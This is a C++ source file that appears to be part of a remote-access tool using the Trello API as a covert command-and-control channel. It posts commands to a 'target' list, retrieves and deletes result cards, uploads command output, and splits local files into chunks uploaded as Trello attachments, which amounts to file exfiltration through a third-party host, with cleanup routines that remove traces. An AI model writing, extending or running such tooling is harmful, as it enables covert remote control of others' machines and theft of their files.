#include "trello_api.h"
#include "config.h"
#include "http_utils.h"

#include <windows.h>
#include <cctype>
#include <iostream>
#include <iomanip>
#include <sstream>
#include <vector>
#include <chrono>
#include <thread>

std::string UrlEncode(const std::string& value) {
    std::ostringstream escaped;
    escaped.fill('0');
    escaped << std::hex;
    for (char c : value) {
        if (isalnum((unsigned char)c) || c == '-' || c == '_' || c == '.' || c == '~') {
            escaped << c;
        } else if (c == ' ') {
            escaped << '+';
        } else {
            escaped << '%' << std::uppercase << std::setw(2) << int((unsigned char)c);
        }
    }
    return escaped.str();
}

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint;
    if (full.find('?') != std::string::npos)
        full += "&key=" + API_KEY + "&token=" + TOKEN;
    else
        full += "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

std::string TruncateCardName(const std::string& name) {
    return name.substr(0, name.size() > 50 ? 50 : name.size());
}

bool UploadResultNameMatches(const std::string& cardName, const std::string& uploadCmd) {
    std::string name = UnescapeJson(cardName);
    if (name.rfind("upload ", 0) != 0) return false;

    std::string expected = TruncateCardName(uploadCmd);
    if (name == expected) return true;

    // Trello may store a shorter title than our local substr(0,50), especially
    // when backslashes were double-escaped before the card was created.
    if (name.size() <= expected.size())
        return expected.compare(0, name.size(), name) == 0;
    return name.compare(0, expected.size(), expected) == 0;
}

std::string CreateTrelloList(const std::string& boardId, const std::string& listName) {
    std::string escapedName = JsonEscape(listName);
    std::cout << "[*] Creating Trello list: " << escapedName << std::endl;
    std::string jsonBody = "{\"name\":\"" + escapedName + "\",\"idBoard\":\"" + boardId + "\"}";
    std::string urlPath = "/1/lists?key=" + API_KEY + "&token=" + TOKEN;
    std::cout << "[*] POSTing to: " << urlPath << std::endl;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    std::cout << "[*] Response: " << resp << std::endl;
    return JsonExtractString(resp, "id");
}

static std::string TruncateForTrelloDesc(const std::string& result) {
    if (result.size() <= TRELLO_DESC_MAX)
        return result;

    const std::string markerPrefix = "\n\n[truncated: output was ";
    const std::string markerSuffix = " chars; showing first ";
    const std::string markerEnd = "]";

    // Reserve space so escaped output + marker still fit under the hard limit.
    const size_t approxMarkerLen =
        markerPrefix.size() + 20 + markerSuffix.size() + 20 + markerEnd.size();
    size_t keep = (TRELLO_DESC_MAX > approxMarkerLen)
        ? (TRELLO_DESC_MAX - approxMarkerLen)
        : TRELLO_DESC_MAX;

    std::string truncated = result.substr(0, keep);
    truncated += markerPrefix + std::to_string(result.size())
              + markerSuffix + std::to_string(keep) + markerEnd;
    return truncated;
}

std::string PostResults(const std::string& command, const std::string& result, const std::string& listId) {
    std::string safeResult = TruncateForTrelloDesc(result);

    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(listId) +
        "\",\"name\":\"" + JsonEscape(TruncateCardName(command)) +
        "\",\"desc\":\"" + JsonEscape(safeResult) + "\"}";

    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    return HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
}

// returns the card id
std::string PostCommandToTarget(const std::string& cmdListId, const std::string& command) {
    std::string fullQuery = "?key=" + API_KEY + "&token=" + TOKEN +
                            "&idList=" + cmdListId +
                            "&name=" + UrlEncode(command);
    std::wstring wPath = std::wstring(L"/1/cards") + std::wstring(fullQuery.begin(), fullQuery.end());
    std::string resp = HttpPost(L"api.trello.com", wPath.c_str(), "");
    std::cout << "[+] Command posted.\n";
    return JsonExtractString(resp, "id");
}

void DeleteCommandCard(const std::string& cardId) {
    std::string deletePath = "/1/cards/" + cardId;
    std::wstring wDeletePath = BuildPath(deletePath);
    HttpDelete(L"api.trello.com", wDeletePath.c_str());
}

bool FetchSingleResultForTarget(const std::string& resListId, std::string& command, std::string& output) {
    std::string listPath = "/1/lists/" + resListId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) return false;

    std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");
    std::vector<std::string> cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    if (cardIds.empty()) return false;

    size_t count = cardIds.size();
    if (cardNames.size() < count) count = cardNames.size();
    if (cardDescs.size() < count) count = cardDescs.size();

    for (size_t i = 0; i < count; ++i) {
        std::string desc = UnescapeJson(cardDescs[i]);
        if (desc.rfind("TRELLO_FILE_MANIFEST:", 0) == 0 ||
            desc.rfind("https://", 0) == 0 ||
            desc.rfind("http://", 0) == 0) {
            continue;
        }

        command = UnescapeJson(cardNames[i]);
        output  = desc;

        std::string deletePath = "/1/cards/" + cardIds[i];
        std::wstring wDeletePath = BuildPath(deletePath);
        HttpDelete(L"api.trello.com", wDeletePath.c_str());
        return true;
    }

    return false;
}

bool FetchAllResultsForTarget(const std::string& resListId) {
    std::string cmd, out;
    bool found = false;
    while (FetchSingleResultForTarget(resListId, cmd, out)) {
        std::cout << out;
        if (!out.empty() && out.back() != '\n')
            std::cout << std::endl;
        found = true;
    }
    return found;
}

void DeleteAllCardsInList(const std::string& listId) {
    std::string listPath = "/1/lists/" + listId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    for (const auto& cardId : JsonExtractArrayStrings(cardsJson, "id")) {
        std::string deletePath = "/1/cards/" + cardId;
        HttpDelete(L"api.trello.com", BuildPath(deletePath).c_str());
    }
}

bool ArchiveList(const std::string& listId) {
    std::string putPath = "/1/lists/" + listId + "?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wPutPath(putPath.begin(), putPath.end());
    std::string resp = HttpPut(L"api.trello.com", wPutPath.c_str(), "{\"closed\":true}");
    return !resp.empty();
}

void DeleteCardByNameInList(const std::string& listId, const std::string& cardName) {
    std::string listPath = "/1/lists/" + listId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    auto ids   = JsonExtractArrayStrings(cardsJson, "id");
    auto names = JsonExtractArrayStrings(cardsJson, "name");
    for (size_t i = 0; i < names.size(); ++i) {
        if (names[i] == cardName) {
            HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + ids[i]).c_str());
            break;
        }
    }
}

std::string CreateTrelloCard(const std::string& listId, const std::string& cardName) {
    std::string escapedName = JsonEscape(TruncateCardName(cardName));
    std::string jsonBody = "{\"name\":\"" + escapedName + "\",\"idList\":\"" + listId + "\"}";
    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    return JsonExtractString(resp, "id");
}

static bool ExtractUrlFromJson(const std::string& json, std::string& outUrl) {
    std::string key = "\"url\":\"";
    size_t startPos = json.find(key);
    if (startPos == std::string::npos) return false;

    startPos += key.length();
    size_t endPos = json.find("\"", startPos);
    if (endPos == std::string::npos) return false;

    outUrl = json.substr(startPos, endPos - startPos);
    return true;
}

bool UpdateCardDesc(const std::string& cardId, const std::string& description) {
    std::string jsonBody = "{\"desc\":\"" + JsonEscape(description) + "\"}";
    std::string urlPath = "/1/cards/" + cardId + "?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPut(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    return !resp.empty();
}

static bool LooksLikeAttachmentUrl(const std::string& value) {
    return value.rfind("https://", 0) == 0 || value.rfind("http://", 0) == 0;
}

bool UploadCardAttachment(const std::string& cardId,
                          const std::string& fileName,
                          const std::vector<uint8_t>& data,
                          std::string& outAttachUrl) {
    std::string urlPath = "/1/cards/" + cardId + "/attachments?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wPath(urlPath.begin(), urlPath.end());
    std::string jsonResponse = HttpPostMultipart(
        L"api.trello.com", wPath.c_str(), "file", fileName, data);
    if (jsonResponse.empty())
        return false;

    if (!ExtractUrlFromJson(jsonResponse, outAttachUrl))
        return false;

    if (!LooksLikeAttachmentUrl(outAttachUrl))
        return false;

    if (!UpdateCardDesc(cardId, outAttachUrl))
        return false;

    return true;
}

// ------------------------------------------------------------
// Chunked file upload (from testing/test.cpp)
// ------------------------------------------------------------
static const uint64_t TRELLO_CHUNK_BYTES =
    (uint64_t)TRELLO_ATTACHMENT_MAX_BYTES - (64ull * 1024);

static std::string TrimFilePath(const std::string& path) {
    size_t first = path.find_first_not_of(" \t\n\r\"'");
    if (first == std::string::npos) return "";
    size_t last = path.find_last_not_of(" \t\n\r\"'");
    return path.substr(first, (last - first + 1));
}

static std::string FileBaseName(const std::string& path) {
    size_t pos = path.find_last_of("/\\");
    if (pos == std::string::npos) return path;
    return path.substr(pos + 1);
}

static std::string Pad3(int n) {
    char buf[16];
    snprintf(buf, sizeof(buf), "%03d", n);
    return buf;
}

static std::string MakePartFileName(const std::string& originalName, int index, int total) {
    if (total <= 1) return originalName;
    return originalName + ".part" + Pad3(index) + "of" + Pad3(total);
}

static std::string BuildManifest(const std::string& originalName, uint64_t totalBytes,
                                 uint64_t chunkBytes, int parts) {
    return std::string("TRELLO_FILE_MANIFEST:") +
           "{\"originalName\":\"" + JsonEscape(originalName) +
           "\",\"totalBytes\":" + std::to_string(totalBytes) +
           ",\"chunkBytes\":" + std::to_string(chunkBytes) +
           ",\"parts\":" + std::to_string(parts) + "}";
}

struct LocalFileInfo {
    bool ok = false;
    std::string error;
    std::string path;
    std::string fileName;
    uint64_t size = 0;
};

struct LocalFileChunk {
    bool ok = false;
    std::string error;
    std::vector<uint8_t> data;
};

static LocalFileInfo GetLocalFileInfo(const std::string& path) {
    LocalFileInfo result;
    std::string filePath = TrimFilePath(path);
    if (filePath.empty()) {
        result.error = "Empty file path.";
        return result;
    }

    DWORD attrs = GetFileAttributesA(filePath.c_str());
    if (attrs == INVALID_FILE_ATTRIBUTES) {
        result.error = "File not found. Error: " + std::to_string(GetLastError());
        return result;
    }
    if (attrs & FILE_ATTRIBUTE_DIRECTORY) {
        result.error = "Path is a directory, not a file.";
        return result;
    }

    HANDLE hFile = CreateFileA(filePath.c_str(), GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        result.error = "Cannot open file. Error: " + std::to_string(GetLastError());
        return result;
    }

    LARGE_INTEGER fileSize{};
    if (!GetFileSizeEx(hFile, &fileSize) || fileSize.QuadPart <= 0) {
        CloseHandle(hFile);
        result.error = "File is empty or size query failed.";
        return result;
    }
    CloseHandle(hFile);

    result.path = filePath;
    result.fileName = FileBaseName(filePath);
    result.size = (uint64_t)fileSize.QuadPart;
    result.ok = true;
    return result;
}

static LocalFileChunk ReadLocalFileChunk(const std::string& path, uint64_t offset, DWORD length) {
    LocalFileChunk result;
    if (length == 0) {
        result.error = "Requested chunk length is 0.";
        return result;
    }

    HANDLE hFile = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        result.error = "Cannot open file. Error: " + std::to_string(GetLastError());
        return result;
    }

    LARGE_INTEGER li{};
    li.QuadPart = (LONGLONG)offset;
    if (!SetFilePointerEx(hFile, li, NULL, FILE_BEGIN)) {
        CloseHandle(hFile);
        result.error = "Seek failed. Error: " + std::to_string(GetLastError());
        return result;
    }

    result.data.resize(length);
    DWORD bytesRead = 0;
    if (!ReadFile(hFile, result.data.data(), length, &bytesRead, NULL) || bytesRead != length) {
        CloseHandle(hFile);
        result.error = "Failed to read chunk. Error: " + std::to_string(GetLastError());
        result.data.clear();
        return result;
    }
    CloseHandle(hFile);

    result.ok = true;
    return result;
}

static void DeleteUploadedAttachments(const std::string& cardId,
                                      const std::vector<std::string>& attachmentIds) {
    for (const std::string& id : attachmentIds) {
        if (id.empty()) continue;
        std::string urlPath = "/1/cards/" + cardId + "/attachments/" + id;
        HttpDelete(L"api.trello.com", BuildPath(urlPath).c_str());
    }
}

bool UploadFileToTrello(const std::string& filePath,
                        const std::string& cardId,
                        std::string& outAttachUrl,
                        std::string& outErrorMessage) {
    LocalFileInfo info = GetLocalFileInfo(filePath);
    if (!info.ok) {
        outErrorMessage = "File read failed: " + info.error;
        return false;
    }

    const uint64_t chunkSize = TRELLO_CHUNK_BYTES;
    int totalParts = (int)((info.size + chunkSize - 1) / chunkSize);
    if (totalParts < 1) {
        outErrorMessage = "Invalid part count.";
        return false;
    }

    std::string urlPath = "/1/cards/" + cardId + "/attachments?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wPath(urlPath.begin(), urlPath.end());

    std::vector<std::string> uploadedIds;
    std::string firstUrl;

    for (int i = 1; i <= totalParts; ++i) {
        uint64_t offset = (uint64_t)(i - 1) * chunkSize;
        uint64_t remaining = info.size - offset;
        DWORD thisLen = (DWORD)((remaining > chunkSize) ? chunkSize : remaining);

        LocalFileChunk chunk = ReadLocalFileChunk(info.path, offset, thisLen);
        if (!chunk.ok) {
            DeleteUploadedAttachments(cardId, uploadedIds);
            outErrorMessage = "Failed to read part " + std::to_string(i) + " of " +
                              std::to_string(totalParts) + ": " + chunk.error;
            return false;
        }

        std::string partName = MakePartFileName(info.fileName, i, totalParts);
        std::string jsonResponse = HttpPostMultipart(
            L"api.trello.com", wPath.c_str(), "file", partName, chunk.data);

        if (jsonResponse.empty()) {
            DeleteUploadedAttachments(cardId, uploadedIds);
            outErrorMessage = "WinHTTP POST failed on part " + std::to_string(i) +
                              " of " + std::to_string(totalParts) + ".";
            return false;
        }

        std::string attachUrl;
        if (!ExtractUrlFromJson(jsonResponse, attachUrl)) {
            DeleteUploadedAttachments(cardId, uploadedIds);
            outErrorMessage = "Failed to parse URL from part " + std::to_string(i) +
                              " response: " + jsonResponse;
            return false;
        }
        if (firstUrl.empty()) firstUrl = attachUrl;

        std::string attachId = JsonExtractString(jsonResponse, "id");
        if (!attachId.empty())
            uploadedIds.push_back(attachId);

        if (i < totalParts)
            Sleep(150);
    }

    outAttachUrl = firstUrl;

    std::string manifest = BuildManifest(info.fileName, info.size, chunkSize, totalParts);
    if (!UpdateCardDesc(cardId, manifest)) {
        outErrorMessage = "Parts uploaded, but failed to write manifest to card description.";
        return false;
    }

    return true;
}
